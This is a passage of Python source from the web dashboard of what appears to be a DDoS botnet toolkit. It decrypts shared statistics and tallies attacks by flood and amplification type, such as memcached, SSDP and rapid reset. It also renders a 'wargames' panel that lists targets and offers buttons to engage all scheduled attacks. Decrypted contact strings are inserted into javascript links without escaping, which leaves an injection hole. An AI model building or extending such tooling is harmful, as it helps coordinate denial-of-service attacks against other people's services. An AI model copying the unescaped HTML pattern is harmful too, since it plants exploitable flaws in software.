                                mothership_fraggle = mothership_fraggle + grid_fraggle
                            except (ValueError, IndexError, KeyError, AttributeError, TypeError):
                                grid_fraggle = nodec_text
                            grid_sniper = str("2OwgWPTsDw8k6f6sgnGLOw8vAb1PSrs+NkeLNPxEyJO3ahKV0Q==") # not sniper present
                            self.decrypt(grid_key, grid_sniper)
                            if self.decryptedtext:
                                grid_sniper = self.decryptedtext
                            else:
                                grid_sniper = nodec_text
                            self.decryptedtext = "" # clean decryptedtext buffer
                            try: # parse for int
                                grid_sniper = int(grid_sniper)
                                mothership_sniper = mothership_sniper + grid_sniper
                            except (ValueError, IndexError, KeyError, AttributeError, TypeError):
                                grid_sniper = nodec_text
                            grid_ufoack = str("2OwgWPTsDw8k6f6sgnGLOw8vAb1PSrs+NkeLNPxEyJO3ahKV0Q==") # not ufoack present
                            self.decrypt(grid_key, grid_ufoack)
                            if self.decryptedtext:
                                grid_ufoack = self.decryptedtext
                            else:
                                grid_ufoack = nodec_text
                            self.decryptedtext = "" # clean decryptedtext buffer
                            try: # parse for int
                                grid_ufoack = int(grid_ufoack)
                                mothership_ufoack = mothership_ufoack + grid_ufoack
                            except (ValueError, IndexError, KeyError, AttributeError, TypeError):
                                grid_ufoack = nodec_text
                            grid_uforst = str("2OwgWPTsDw8k6f6sgnGLOw8vAb1PSrs+NkeLNPxEyJO3ahKV0Q==") # not uforst present
                            self.decrypt(grid_key, grid_uforst)
                            if self.decryptedtext:
                                grid_uforst = self.decryptedtext
                            else:
                                grid_uforst = nodec_text
                            self.decryptedtext = "" # clean decryptedtext buffer
                            try: # parse for int
                                grid_uforst = int(grid_uforst)
                                mothership_uforst = mothership_uforst + grid_uforst
                            except (ValueError, IndexError, KeyError, AttributeError, TypeError):
                                grid_uforst = nodec_text
                            grid_droper = str("2OwgWPTsDw8k6f6sgnGLOw8vAb1PSrs+NkeLNPxEyJO3ahKV0Q==") # not droper present
                            self.decrypt(grid_key, grid_droper)
                            if self.decryptedtext:
                                grid_droper = self.decryptedtext
                            else:
                                grid_droper = nodec_text
                            self.decryptedtext = "" # clean decryptedtext buffer
                            try: # parse for int
                                grid_droper = int(grid_droper)
                                mothership_droper = mothership_droper + grid_droper
                            except (ValueError, IndexError, KeyError, AttributeError, TypeError):
                                grid_droper = nodec_text
                            grid_overlap = str("2OwgWPTsDw8k6f6sgnGLOw8vAb1PSrs+NkeLNPxEyJO3ahKV0Q==") # not overlap present
                            self.decrypt(grid_key, grid_overlap)
                            if self.decryptedtext:
                                grid_overlap = self.decryptedtext
                            else:
                                grid_overlap = nodec_text
                            self.decryptedtext = "" # clean decryptedtext buffer
                            try: # parse for int
                                grid_overlap = int(grid_overlap)
                                mothership_overlap = mothership_overlap + grid_overlap
                            except (ValueError, IndexError, KeyError, AttributeError, TypeError):
                                grid_overlap = nodec_text
                            grid_pinger = str("2OwgWPTsDw8k6f6sgnGLOw8vAb1PSrs+NkeLNPxEyJO3ahKV0Q==") # not pinger present
                            self.decrypt(grid_key, grid_pinger)
                            if self.decryptedtext:
                                grid_pinger = self.decryptedtext
                            else:
                                grid_pinger = nodec_text
                            self.decryptedtext = "" # clean decryptedtext buffer
                            try: # parse for int
                                grid_pinger = int(grid_pinger)
                                mothership_pinger = mothership_pinger + grid_pinger
                            except (ValueError, IndexError, KeyError, AttributeError, TypeError):
                                grid_pinger = nodec_text
                            grid_ufoudp = str("2OwgWPTsDw8k6f6sgnGLOw8vAb1PSrs+NkeLNPxEyJO3ahKV0Q==") # not ufoudp present
                            self.decrypt(grid_key, grid_ufoudp)
                            if self.decryptedtext:
                                grid_ufoudp = self.decryptedtext
                            else:
                                grid_ufoudp = nodec_text
                            self.decryptedtext = "" # clean decryptedtext buffer
                            try: # parse for int
                                grid_ufoudp = int(grid_ufoudp)
                                mothership_ufoudp = mothership_ufoudp + grid_ufoudp
                            except (ValueError, IndexError, KeyError, AttributeError, TypeError):
                                grid_ufoudp = nodec_text
                        if version == 26:
                            grid_contact = m[25] # contact
                            self.decrypt(grid_key, grid_contact)
                            if self.decryptedtext:
                                grid_contact = self.decryptedtext
                            else:
                                grid_contact = nodec_text
                            self.decryptedtext = "" # clean decryptedtext buffer
                            if len(grid_contact) > 120 or len(grid_contact) < 3: # m[25] = grid_contact (>str3<str120)
                                grid_contact = "<a href=javascript:alert('UNKNOWN!');>View</a>" # js error contact view
                            else:
                                try:
                                    grid_contact = grid_contact.replace("b'", "")
                                    grid_contact = grid_contact.replace("'", "")
                                    if " " in grid_contact: # m[25] = grid_contact
                                        grid_contact = grid_contact.replace(" ","")
                                    grid_contact = "<a href=javascript:alert('"+str(grid_contact)+"');>View</a>" # js contact view
                                except (ValueError, IndexError, KeyError, AttributeError, TypeError):
                                    grid_contact = "<a href=javascript:alert('UNKNOWN!');>View</a>" # js error contact view              
                            try:            
                                grid_id = m[26] # id
                            except (ValueError, IndexError, KeyError, AttributeError, TypeError):
                                grid_id = '6666666666666666666666666666666666666' # fake id
                        elif version == 17:
                            grid_contact = m[16] # contact
                            self.decrypt(grid_key, grid_contact)
                            if self.decryptedtext:
                                grid_contact = self.decryptedtext
                            else:
                                grid_contact = nodec_text
                            self.decryptedtext = "" # clean decryptedtext buffer
                            grid_contact = str(grid_contact) # contact
                            if len(grid_contact) > 120 or len(grid_contact) < 3: # m[16] = grid_contact (>str3<str120)
                                grid_contact = "<a href=javascript:alert('UNKNOWN!');>View</a>" # js error contact view
                            else:
                                try:
                                    if " " in grid_contact: # m[16] = grid_contact
                                        grid_contact = grid_contact.replace(" ","")
                                    grid_contact = "<a href=javascript:alert('"+str(grid_contact)+"');>View</a>" # js contact view
                                except (ValueError, IndexError, KeyError, AttributeError, TypeError):
                                    grid_contact = "<a href=javascript:alert('UNKNOWN!');>View</a>" # js error contact view
                            try:            
                                grid_id = m[17] # id
                            except (ValueError, IndexError, KeyError, AttributeError, TypeError):
                                grid_id = '6666666666666666666666666666666666666' # fake id
                        elif version == 16:
                            grid_contact = m[15] # contact
                            self.decrypt(grid_key, grid_contact)
                            if self.decryptedtext:
                                grid_contact = self.decryptedtext
                            else:
                                grid_contact = nodec_text
                            self.decryptedtext = "" # clean decryptedtext buffer
                            grid_contact = str(grid_contact) # contact
                            if len(grid_contact) > 120 or len(grid_contact) < 3: # m[15] = grid_contact (>str3<str120)
                                grid_contact = "<a href=javascript:alert('UNKNOWN!');>View</a>" # js error contact view
                            else:
                                try:
                                    if " " in grid_contact: # m[15] = grid_contact
                                        grid_contact = grid_contact.replace(" ","")
                                    grid_contact = "<a href=javascript:alert('"+str(grid_contact)+"');>View</a>" # js contact view
                                except (ValueError, IndexError, KeyError, AttributeError, TypeError):
                                    grid_contact = "<a href=javascript:alert('UNKNOWN!');>View</a>" # js error contact view
                            try:            
                                grid_id = m[16] # id
                            except (ValueError, IndexError, KeyError, AttributeError, TypeError):
                                grid_id = '6666666666666666666666666666666666666' # fake id
                        elif version == 15:
                            grid_contact = m[14] # contact
                            self.decrypt(grid_key, grid_contact)
                            if self.decryptedtext:
                                grid_contact = self.decryptedtext
                            else:
                                grid_contact = nodec_text
                            self.decryptedtext = "" # clean decryptedtext buffer
                            grid_contact = str(grid_contact) # contact
                            if len(grid_contact) > 120 or len(grid_contact) < 3: # m[14] = grid_contact (>str3<str120)
                                grid_contact = "<a href=javascript:alert('UNKNOWN!');>View</a>" # js error contact view
                            else:
                                try:
                                    if " " in grid_contact: # m[14] = grid_contact
                                        grid_contact = grid_contact.replace(" ","")
                                    grid_contact = "<a href=javascript:alert('"+str(grid_contact)+"');>View</a>" # js contact view
                                except (ValueError, IndexError, KeyError, AttributeError, TypeError):
                                    grid_contact = "<a href=javascript:alert('UNKNOWN!');>View</a>" # js error contact view
                            try:            
                                grid_id = m[15] # id
                            except (ValueError, IndexError, KeyError, AttributeError, TypeError):
                                grid_id = '6666666666666666666666666666666666666' # fake id
                        elif version == 12:
                            grid_contact = m[11] # contact
                            self.decrypt(grid_key, grid_contact)
                            if self.decryptedtext:
                                grid_contact = self.decryptedtext
                            else:
                                grid_contact = nodec_text
                            self.decryptedtext = "" # clean decryptedtext buffer
                            grid_contact = str(grid_contact) # contact
                            if len(grid_contact) > 120 or len(grid_contact) < 3: # m[11] = grid_contact (>str3<str120)
                                grid_contact = "<a href=javascript:alert('UNKNOWN!');>View</a>" # js error contact view
                            else:
                                try:
                                    if " " in grid_contact: # m[11] = grid_contact
                                        grid_contact = grid_contact.replace(" ","")
                                    grid_contact = "<a href=javascript:alert('"+str(grid_contact)+"');>View</a>" # js contact view
                                except (ValueError, IndexError, KeyError, AttributeError, TypeError):
                                    grid_contact = "<a href=javascript:alert('UNKNOWN!');>View</a>" # js error contact view
                            try:            
                                grid_id = m[12] # id
                            except (ValueError, IndexError, KeyError, AttributeError, TypeError):
                                grid_id = '6666666666666666666666666666666666666' # fake id
                        elif version == 11:
                            grid_contact = m[10] # contact
                            self.decrypt(grid_key, grid_contact)
                            if self.decryptedtext:
                                grid_contact = self.decryptedtext
                            else:
                                grid_contact = nodec_text
                            self.decryptedtext = "" # clean decryptedtext buffer
                            grid_contact = str(grid_contact) # contact
                            if len(grid_contact) > 120 or len(grid_contact) < 3: # m[10] = grid_contact (>str3<str120)
                                grid_contact = "<a href=javascript:alert('UNKNOWN!');>View</a>" # js error contact view
                            else:
                                try:
                                    if " " in grid_contact: # m[10] = grid_contact
                                        grid_contact = grid_contact.replace(" ","")
                                    grid_contact = "<a href=javascript:alert('"+str(grid_contact)+"');>View</a>" # js contact view
                                except (ValueError, IndexError, KeyError, AttributeError, TypeError):
                                    grid_contact = "<a href=javascript:alert('UNKNOWN!');>View</a>" # js error contact view
                            try:            
                                grid_id = m[11] # id
                            except (ValueError, IndexError, KeyError, AttributeError, TypeError):
                                grid_id = '6666666666666666666666666666666666666' # fake id
                        elif version == 10:
                            grid_contact = m[9] # contact
                            self.decrypt(grid_key, grid_contact)
                            if self.decryptedtext:
                                grid_contact = self.decryptedtext
                            else:
                                grid_contact = nodec_text
                            self.decryptedtext = "" # clean decryptedtext buffer
                            grid_contact = str(grid_contact) # contact
                            if len(grid_contact) > 120 or len(grid_contact) < 3: # m[9] = grid_contact (>str3<str120)
                                grid_contact = "<a href=javascript:alert('UNKNOWN!');>View</a>" # js error contact view
                            else:
                                try:
                                    if " " in grid_contact: # m[9] = grid_contact
                                        grid_contact = grid_contact.replace(" ","")
                                    grid_contact = "<a href=javascript:alert('"+str(grid_contact)+"');>View</a>" # js contact view
                                except (ValueError, IndexError, KeyError, AttributeError, TypeError):
                                    grid_contact = "<a href=javascript:alert('UNKNOWN!');>View</a>" # js error contact view
                            try:            
                                grid_id = m[10] # id
                            except (ValueError, IndexError, KeyError, AttributeError, TypeError):
                                grid_id = '6666666666666666666666666666666666666' # fake id
                        else: 
                            grid_contact = "<a href=javascript:alert('UNKNOWN!');>View</a>" # js error contact view
                            grid_id = '6666666666666666666666666666666666666' # fake id
                    try: # parsing for valid stream struct
                        grid_ranking = str(grid_ranking)
                        if grid_ranking == nodec_text: # hide any data when user is encrypted
                            grid_contact = "<a href=javascript:alert('UNKNOWN!');>View</a>"
                            grid_table += "<tr>" + ("<td align='center'>"+str(nodec_text)+"</td>")*25 + ("<td align='center'>"+str(nodec_text)+"</td>")*18 + "<td align='center'>"+str(grid_contact)+"</td></tr>"
                        else:
                            grid_table += "<tr><td align='center'>"+str(grid_nickname)+"</td><td align='center'>"+str(grid_ranking)+"</td><td align='center'>"+str(grid_totalchargo)+"</td><td align='center'>"+str(grid_dorking)+"</td><td align='center'>"+str(grid_transferred)+"</td><td align='center'>"+str(grid_maxchargo)+"</td><td align='center'>"+str(grid_missions)+"</td><td align='center'>"+str(grid_attacks)+"</td><td align='center'>"+str(grid_loic)+"</td><td align='center'>"+str(grid_loris)+"</td><td align='center'>"+str(grid_ufosyn)+"</td><td align='center'>"+str(grid_spray)+"</td><td align='center'>"+str(grid_smurf)+"</td><td align='center'>"+str(grid_xmas)+"</td><td align='center'>"+str(grid_nuke)+"</td><td align='center'>"+str(grid_tachyon)+"</td><td align='center'>"+str(grid_monlist)+"</td><td align='center'>"+str(grid_fraggle)+"</td><td align='center'>"+str(grid_sniper)+"</td><td align='center'>"+str(grid_ufoack)+"</td><td align='center'>"+str(grid_uforst)+"</td><td align='center'>"+str(grid_droper)+"</td><td align='center'>"+str(grid_overlap)+"</td><td align='center'>"+str(grid_pinger)+"</td><td align='center'>"+str(grid_ufoudp)+"</td><td align='center'>"+str(grid_memcached)+"</td><td align='center'>"+str(grid_chargen)+"</td><td align='center'>"+str(grid_cldap)+"</td><td align='center'>"+str(grid_ssdp)+"</td><td align='center'>"+str(grid_qotd)+"</td><td align='center'>"+str(grid_tftp)+"</td><td align='center'>"+str(grid_wsdisco)+"</td><td align='center'>"+str(grid_coap)+"</td><td align='center'>"+str(grid_mssql)+"</td><td align='center'>"+str(grid_arms)+"</td><td align='center'>"+str(grid_plex)+"</td><td align='center'>"+str(grid_netbios)+"</td><td align='center'>"+str(grid_ripv1)+"</td><td align='center'>"+str(grid_middlebox)+"</td><td align='center'>"+str(grid_slowread)+"</td><td align='center'>"+str(grid_goldeneye)+"</td><td align='center'>"+str(grid_rapidreset)+"</td><td align='center'>"+str(grid_finflood)+"</td><td align='center'>"+str(grid_contact)+"</td></tr>"
                    except (ValueError, IndexError, KeyError, AttributeError, TypeError):
                        grid_table += "<tr>" + ("<td align='center'>ERROR!</td>")*43 + "</tr>"
                grid_table += "</table><br>"
                l = time.ctime(os.path.getmtime(self.grid_file)) # get last modified time
                mother_table = "<center><u>MOTHERSHIP STATS:</u> (Last Update: <font color='green'>"+str(l)+"</font>)</center><br><table cellpadding='5' cellspacing='5' border='1'><tr><td><font color='green'>MEMBERS:</font></td><td align='right'><font color='green'>"+str(mothership_members)+"</font></td><td><font color='orange' size='4'>-</font></td><td align='right'><font color='orange' size='4'>"+str(unknown_members)+"</font></td><td><font color='white' size='4'>*</font></td><td align='right'><font color='white' size='4'>"+str(member_1)+"</font></td><td><font color='cyan' size='4'>**</font></td><td align='right'><font color='cyan' size='4'>"+str(member_2)+"</font></td><td><font color='blueviolet' size='4'>***</font></td><td align='right'><font color='blueviolet' size='4'>"+str(member_3)+"</font></td><td><font color='blue' size='4'>****</font></td><td align='right'><font color='blue' size='4'>"+str(member_4)+"</font></td><td><font color='red' size='4'>&#x25BC;</font></td><td align='right'><font color='red' size='4'>"+str(member_5)+"</font></td></tr></table><br><table cellpadding='5' cellspacing='5' border='1'><tr><td>MISSIONS:</td><td align='right'>"+str(mothership_missions)+"</td><td>ATTACKS:</td><td align='right'>"+str(mothership_attacks)+"</td><td>CHARGO (ACTIVE!):</td><td align='right'>"+str(mothership_chargo)+"</td><td>DORKING:</td><td align='right'>"+str(mothership_dorking)+"</td><td>TRANSF:</td><td align='right'>"+str(mothership_transferred)+"</td><td>MAX.CHARGO:</td><td align='right'>"+str(mothership_maxchargo)+"</td></tr></table><br><table cellpadding='5' cellspacing='5' border='1'><tr><td>LOIC:</td><td align='right'>"+str(mothership_loic)+"</td><td>LORIS:</td><td align='right'>"+str(mothership_loris)+"</td><td>UFOSYN:</td><td align='right'>"+str(mothership_ufosyn)+"</td><td>SPRAY:</td><td align='right'>"+str(mothership_spray)+"</td><td>SMURF:</td><td align='right'>"+str(mothership_smurf)+"</td></tr><tr><td>XMAS:</td><td align='right'>"+str(mothership_xmas)+"</td><td>NUKE:</td><td align='right'>"+str(mothership_nuke)+"</td><td>TACHYON:</td><td align='right'>"+str(mothership_tachyon)+"</td><td>MONLIST:</td><td align='right'>"+str(mothership_monlist)+"</td></tr><tr><td>FRAGGLE:</td><td align='right'>"+str(mothership_fraggle)+"</td><td>SNIPER:</td><td align='right'>"+str(mothership_sniper)+"</td><td>UFOACK:</td><td align='right'>"+str(mothership_ufoack)+"</td><td>UFORST:</td><td align='right'>"+str(mothership_uforst)+"</td></tr><tr><td>DROPER:</td><td align='right'>"+str(mothership_droper)+"</td><td>OVERLAP:</td><td align='right'>"+str(mothership_overlap)+"</td><td>PINGER:</td><td align='right'>"+str(mothership_pinger)+"</td><td>UFOUDP:</td><td align='right'>"+str(mothership_ufoudp)+"</td></tr><tr><td>MEMCACHED:</td><td align='right'>"+str(mothership_memcached)+"</td><td>CHARGEN:</td><td align='right'>"+str(mothership_chargen)+"</td><td>CLDAP:</td><td align='right'>"+str(mothership_cldap)+"</td><td>SSDP:</td><td align='right'>"+str(mothership_ssdp)+"</td></tr><tr><td>QOTD:</td><td align='right'>"+str(mothership_qotd)+"</td><td>TFTP:</td><td align='right'>"+str(mothership_tftp)+"</td><td>WSDISCO:</td><td align='right'>"+str(mothership_wsdisco)+"</td><td>COAP:</td><td align='right'>"+str(mothership_coap)+"</td></tr><tr><td>MSSQL:</td><td align='right'>"+str(mothership_mssql)+"</td><td>ARMS:</td><td align='right'>"+str(mothership_arms)+"</td><td>PLEX:</td><td align='right'>"+str(mothership_plex)+"</td><td>NETBIOS:</td><td align='right'>"+str(mothership_netbios)+"</td></tr><tr><td>RIPV1:</td><td align='right'>"+str(mothership_ripv1)+"</td><td>MIDDLEBOX:</td><td align='right'>"+str(mothership_middlebox)+"</td><td>SLOWREAD:</td><td align='right'>"+str(mothership_slowread)+"</td><td>GOLDENEYE:</td><td align='right'>"+str(mothership_goldeneye)+"</td></tr><tr><td>RAPIDRESET:</td><td align='right'>"+str(mothership_rapidreset)+"</td><td>FINFLOOD:</td><td align='right'>"+str(mothership_finflood)+"</td></tr></table><br><hr><br>"
                f.write(mother_table)
                f.write(grid_table)
                f.write(end_mark)
                f.close()  
            else: # not valid stream data
                pass
        if page == "/cmd_decrypt_grid_update":
            if not os.path.exists('/tmp/out'):
                open('/tmp/out', 'w').close()
            with open('/tmp/out', 'r', errors='replace') as f:
                self.pages["/cmd_decrypt_grid_update"] = "<pre>"+f.read()+"<pre>"
        if page == "/cmd_decrypt_wargames":
            self.pages["/cmd_decrypt_wargames"] = "<pre>Waiting for decrypting results...</pre>"
            wargames_join_flag = False # anti-join flag for non decrypted wargames
            try:
                wargames_deckey = pGet["wargames_deckey"]
            except (ValueError, IndexError, KeyError, AttributeError, TypeError):
                wargames_deckey = ""
            end_mark = "[Info] [AI] End of decryption."
            if wargames_deckey != "": # wargames decryption
                nodec_text = "KEY?"
                try: # read global army supply from configuration file (json)
                    with open(self.mothership_supplycfg_file) as data_file:
                        data = json.load(data_file)
                except (OSError, ValueError):
                    if os.path.exists(self.mothership_supplycfg_file) == True:
                        print('[Error] [AI] Cannot open: "core/json/supplycfg.json" -> [Aborting!]\n')
                        return
                    else: # generate default global army supply configuration file
                        print('[Info] [AI] Cannot found: "core/json/supplycfg.json" -> [Generating!]')
                        with open(self.mothership_supplycfg_file, "w") as f:
                            json.dump({"botnet": 1, "loic": 0, "loris": 0, "ufosyn": 0, "spray": 0, "smurf": 0, "xmas": 0, "nuke": 0, "tachyon": 0, "monlist": 0, "fraggle": 0, "sniper": 0, "ufoack": 0, "uforst": 0, "droper": 0, "overlap": 0, "pinger": 0, "ufoudp": 0, "memcached": 0, "chargen": 0, "cldap": 0, "ssdp": 0, "qotd": 0, "tftp": 0, "wsdisco": 0, "coap": 0, "mssql": 0, "arms": 0, "plex": 0, "netbios": 0, "ripv1": 0, "middlebox": 0, "rapidreset": 0, "slowread": 0, "goldeneye": 0, "finflood": 0}, f, indent=4)
                with open(self.mothership_supplycfg_file) as data_file:
                    data = json.load(data_file)
                self.supply_botnet = data["botnet"]
                self.supply_loic = data["loic"]
                self.supply_loris = data["loris"]
                self.supply_ufosyn = data["ufosyn"]
                self.supply_spray = data["spray"]
                self.supply_smurf = data["smurf"]
                self.supply_xmas = data["xmas"]
                self.supply_nuke = data["nuke"]
                self.supply_tachyon = data["tachyon"]
                self.supply_monlist = data["monlist"]
                self.supply_fraggle = data["fraggle"]
                self.supply_sniper = data["sniper"]
                self.supply_ufoack = data["ufoack"]
                self.supply_uforst = data["uforst"]
                self.supply_droper = data["droper"]
                self.supply_overlap = data["overlap"]
                self.supply_pinger = data["pinger"]
                self.supply_ufoudp = data["ufoudp"]
                self.supply_memcached = data.get("memcached", 0)
                self.supply_chargen = data.get("chargen", 0)
                self.supply_cldap = data.get("cldap", 0)
                self.supply_ssdp = data.get("ssdp", 0)
                self.supply_qotd = data.get("qotd", 0)
                self.supply_tftp = data.get("tftp", 0)
                self.supply_wsdisco = data.get("wsdisco", 0)
                self.supply_coap = data.get("coap", 0)
                self.supply_mssql = data.get("mssql", 0)
                self.supply_arms = data.get("arms", 0)
                self.supply_plex = data.get("plex", 0)
                self.supply_netbios = data.get("netbios", 0)
                self.supply_ripv1 = data.get("ripv1", 0)
                self.supply_middlebox = data.get("middlebox", 0)
                self.supply_rapidreset = data.get("rapidreset", 0)
                self.supply_slowread = data.get("slowread", 0)
                self.supply_goldeneye = data.get("goldeneye", 0)
                self.supply_finflood = data.get("finflood", 0)
                f = open(self.wargames_file,"r")
                ls = f.readlines()
                f.close()
                if ls:
                    wargames_autopanel = "<u>MASSIVE ACTION</u>:<br><br><table cellpadding='5' cellspacing='5' border='1'><tr><td align='center'><button title='Remove ALL: -CLOSED-' onclick=JobRemoveAll('"+str(wargames_deckey)+"')>-PURGE-</button></td><td align='center'><button style='background-color:cyan;height:50px;width:120px' title='Engage ALL: -ONGOING-' onclick=JobAddAll()>ENGAGE ALL!</button></td><td align='center'><button style='background-color:red;height:50px;width:120px' title='Cancel ALL: JOINED!' onclick=JobCancelAll()>PANIC!!!</button></td></tr></table><br><br>"
                    wargames_supply = "<u>GLOBAL ARMY SUPPLY (rounds)</u>:<br><br><table cellpadding='5' cellspacing='5' border='1'><tr><td align='center'>BOTNET ("+str(self.total_botnet)+"):</td><td align='center'>LOIC:</td><td align='center'>LORIS:</td><td align='center'>UFOSYN:</td><td align='center'>SPRAY:</td><td align='center'>FRAGGLE:</td><td align='center'>SNIPER:</td><td align='center'>UFOACK:</td><td align='center'>UFORST:</td></tr><tr><td align='center'><input type='number' min='1' max='99999' required id='supply_botnet' value='"+str(self.supply_botnet)+"' style='text-align: center;' readonly></td><td align='center'><input type='number' min='0' max='99999' required id='supply_loic' value='"+str(self.supply_loic)+"' style='text-align: center;' readonly></td><td align='center'><input type='number' min='0' max='99999' required id='supply_loris' value='"+str(self.supply_loris)+"' style='text-align: center;' readonly></td><td align='center'><input type='number' min='0' max='99999' required id='supply_ufosyn' value='"+str(self.supply_ufosyn)+"' style='text-align: center;' readonly></td><td align='center'><input type='number' min='0' max='99999' required id='supply_spray' value='"+str(self.supply_spray)+"' style='text-align: center;' readonly></td><td align='center'><input type='number' min='0' max='99999' required id='supply_fraggle' value='"+str(self.supply_fraggle)+"' style='text-align: center;' readonly></td><td align='center'><input type='number' min='0' max='99999' required id='supply_sniper' value='"+str(self.supply_sniper)+"' style='text-align: center;' readonly></td><td align='center'><input type='number' min='0' max='99999' required id='supply_ufoack' value='"+str(self.supply_ufoack)+"' style='text-align: center;' readonly></td><td align='center'><input type='number' min='0' max='99999' required id='supply_uforst' value='"+str(self.supply_uforst)+"' style='text-align: center;' readonly></td></tr><tr><td align='center'>SMURF:</td><td align='center'>XMAS:</td><td align='center'>NUKE:</td><td align='center'>TACHYON:</td><td align='center'>MONLIST:</td><td align='center'>DROPER:</td><td align='center'>OVERLAP:</td><td align='center'>PINGER:</td><td align='center'>UFOUDP:</td></tr><tr><td align='center'><input type='number' min='0' max='99999' required id='supply_smurf' value='"+str(self.supply_smurf)+"' style='text-align: center;' readonly></td><td align='center'><input type='number' min='0' max='99999' required id='supply_xmas' value='"+str(self.supply_xmas)+"' style='text-align: center;' readonly></td><td align='center'><input type='number' min='0' max='99999' required id='supply_nuke' value='"+str(self.supply_nuke)+"' style='text-align: center;' readonly></td><td align='center'><input type='number' min='0' max='99999' required id='supply_tachyon' value='"+str(self.supply_tachyon)+"' style='text-align: center;' readonly></td><td align='center'><input type='number' min='0' max='99999' required id='supply_monlist' value='"+str(self.supply_monlist)+"' style='text-align: center;' readonly></td><td align='center'><input type='number' min='0' max='99999' required id='supply_droper' value='"+str(self.supply_droper)+"' style='text-align: center;' readonly></td><td align='center'><input type='number' min='0' max='99999' required id='supply_overlap' value='"+str(self.supply_overlap)+"' style='text-align: center;' readonly></td><td align='center'><input type='number' min='0' max='99999' required id='supply_pinger' value='"+str(self.supply_pinger)+"' style='text-align: center;' readonly></td><td align='center'><input type='number' min='0' max='99999' required id='supply_ufoudp' value='"+str(self.supply_ufoudp)+"' style='text-align: center;' readonly></td></tr><tr><td align='center'>MEMCACHED:</td><td align='center'>CHARGEN:</td><td align='center'>CLDAP:</td><td align='center'>SSDP:</td><td align='center'>QOTD:</td><td align='center'>TFTP:</td><td align='center'>WSDISCO:</td><td align='center'>COAP:</td><td align='center'>MSSQL:</td></tr><tr><td align='center'><input type='number' min='0' max='99999' required id='supply_memcached' value='"+str(self.supply_memcached)+"' style='text-align: center;' readonly></td><td align='center'><input type='number' min='0' max='99999' required id='supply_chargen' value='"+str(self.supply_chargen)+"' style='text-align: center;' readonly></td><td align='center'><input type='number' min='0' max='99999' required id='supply_cldap' value='"+str(self.supply_cldap)+"' style='text-align: center;' readonly></td><td align='center'><input type='number' min='0' max='99999' required id='supply_ssdp' value='"+str(self.supply_ssdp)+"' style='text-align: center;' readonly></td><td align='center'><input type='number' min='0' max='99999' required id='supply_qotd' value='"+str(self.supply_qotd)+"' style='text-align: center;' readonly></td><td align='center'><input type='number' min='0' max='99999' required id='supply_tftp' value='"+str(self.supply_tftp)+"' style='text-align: center;' readonly></td><td align='center'><input type='number' min='0' max='99999' required id='supply_wsdisco' value='"+str(self.supply_wsdisco)+"' style='text-align: center;' readonly></td><td align='center'><input type='number' min='0' max='99999' required id='supply_coap' value='"+str(self.supply_coap)+"' style='text-align: center;' readonly></td><td align='center'><input type='number' min='0' max='99999' required id='supply_mssql' value='"+str(self.supply_mssql)+"' style='text-align: center;' readonly></td></tr><tr><td align='center'>ARMS:</td><td align='center'>PLEX:</td><td align='center'>NETBIOS:</td><td align='center'>RIPV1:</td><td align='center'>MIDDLEBOX:</td><td align='center'>RAPIDRESET:</td><td align='center'>SLOWREAD:</td><td align='center'>GOLDENEYE:</td><td align='center'>FINFLOOD:</td></tr><tr><td align='center'><input type='number' min='0' max='99999' required id='supply_arms' value='"+str(self.supply_arms)+"' style='text-align: center;' readonly></td><td align='center'><input type='number' min='0' max='99999' required id='supply_plex' value='"+str(self.supply_plex)+"' style='text-align: center;' readonly></td><td align='center'><input type='number' min='0' max='99999' required id='supply_netbios' value='"+str(self.supply_netbios)+"' style='text-align: center;' readonly></td><td align='center'><input type='number' min='0' max='99999' required id='supply_ripv1' value='"+str(self.supply_ripv1)+"' style='text-align: center;' readonly></td><td align='center'><input type='number' min='0' max='99999' required id='supply_middlebox' value='"+str(self.supply_middlebox)+"' style='text-align: center;' readonly></td><td align='center'><input type='number' min='0' max='99999' required id='supply_rapidreset' value='"+str(self.supply_rapidreset)+"' style='text-align: center;' readonly></td><td align='center'><input type='number' min='0' max='99999' required id='supply_slowread' value='"+str(self.supply_slowread)+"' style='text-align: center;' readonly></td><td align='center'><input type='number' min='0' max='99999' required id='supply_goldeneye' value='"+str(self.supply_goldeneye)+"' style='text-align: center;' readonly></td><td align='center'><input type='number' min='0' max='99999' required id='supply_finflood' value='"+str(self.supply_finflood)+"' style='text-align: center;' readonly></td></tr><tr><td colspan='9' align='center'><button id='supply_edit' title='Edit global army supply...' value='EDIT' onclick=EditSupply()>EDIT</button></td></tr></table><br><br>"
                else:
                    wargames_autopanel = ""
                    wargames_supply = ""
                wargames_table = wargames_autopanel + wargames_supply +"<table cellpadding='5' cellspacing='5' border='1'><tr><td align='center'><a id='filter_creation' style='color:red;text-decoration:underline red;' onclick=javascript:JobFilter('creation','"+str(wargames_deckey)+"');>CREATION:</a></td><td align='center'><a id='filter_target' style='color:red;text-decoration:underline red;' onclick=javascript:JobFilter('target','"+str(wargames_deckey)+"')>TARGET:</a></td><td align='center'><a id='filter_estimated' style='color:red;text-decoration:underline red;' onclick=javascript:JobFilter('estimated','"+str(wargames_deckey)+"')>DATE:</a></td><td align='center'><u>ETA:</u></td><td align='center'><u>ACTION:</u></td><td align='center'><u>STATUS:</u></td></tr>"
                f = open("/tmp/out", "w")
                self.list_wargames_rev = reversed(self.list_wargames) # order by DESC
                wargames_id = 1
                for m in self.list_wargames_rev: # list = creation, target, estimated
                    if wargames_msg_sep in m:
                        m = m.split(wargames_msg_sep)
                        wargames_creation = m[0] # creation date
                        self.decrypt(wargames_deckey, wargames_creation)
                        if self.decryptedtext:
                            wargames_creation = self.decryptedtext
                        else:
                            wargames_creation = nodec_text
                        self.decryptedtext = "" # clean decryptedtext buffer
                        wargames_target = m[1] # target
                        wargames_target_joined = wargames_target
                        self.decrypt(wargames_deckey, wargames_target)
                        if self.decryptedtext:
                            wargames_target = self.decryptedtext
                            if wargames_target.startswith("www."):
                                wargames_target = wargames_target.replace("www.","")
                        else:
                            wargames_target = nodec_text
                        self.decryptedtext = "" # clean decryptedtext buffer
                        wargames_estimated = m[2] # estimated time
                        self.decrypt(wargames_deckey, wargames_estimated)
                        if self.decryptedtext:
                            wargames_estimated = self.decryptedtext
                            wargames_join_flag = True
                        else:
                            wargames_estimated = nodec_text
                        self.decryptedtext = "" # clean decryptedtext buffer
                    else:
                        wargames_target = "KEY?"
                    now = strftime("%d-%m-%Y %H:%M:%S", gmtime())
                    now = strptime(now, "%d-%m-%Y %H:%M:%S")
                    try:
                        wargames_creation = strptime(wargames_creation, "%d-%m-%Y %H:%M:%S")
                        wargames_estimated = strptime(wargames_estimated, "%d-%m-%Y %H:%M:%S")
